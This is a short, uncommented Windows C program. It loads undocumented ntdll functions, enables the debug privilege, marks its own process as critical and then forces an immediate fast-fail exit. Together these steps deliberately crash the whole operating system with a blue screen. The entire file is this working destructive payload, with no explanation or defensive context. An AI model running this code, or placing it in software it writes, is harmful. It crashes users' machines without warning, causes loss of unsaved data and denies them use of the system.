#include <windows.h>
#include <intrin.h>

typedef LONG NTSTATUS;
typedef NTSTATUS (NTAPI *pfnRtlAdjustPrivilege)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef NTSTATUS (NTAPI *pfnRtlSetProcessIsCritical)(BOOLEAN, PBOOLEAN, BOOLEAN);

#define SE_DEBUG_PRIVILEGE 20

#ifndef FAST_FAIL_FATAL_APP_EXIT
#define FAST_FAIL_FATAL_APP_EXIT 7
#endif

int main(void) {
    BOOLEAN bEnabled = FALSE;
    BOOLEAN bOld = FALSE;
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll == NULL) return 1;

    pfnRtlAdjustPrivilege RtlAdjustPrivilege =
        (pfnRtlAdjustPrivilege)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
    pfnRtlSetProcessIsCritical RtlSetProcessIsCritical =
        (pfnRtlSetProcessIsCritical)GetProcAddress(hNtdll, "RtlSetProcessIsCritical");

    if (RtlAdjustPrivilege == NULL || RtlSetProcessIsCritical == NULL) return 1;

    RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, TRUE, FALSE, &bEnabled);
    RtlSetProcessIsCritical(TRUE, &bOld, FALSE);

    __fastfail(FAST_FAIL_FATAL_APP_EXIT);
    return 0;
}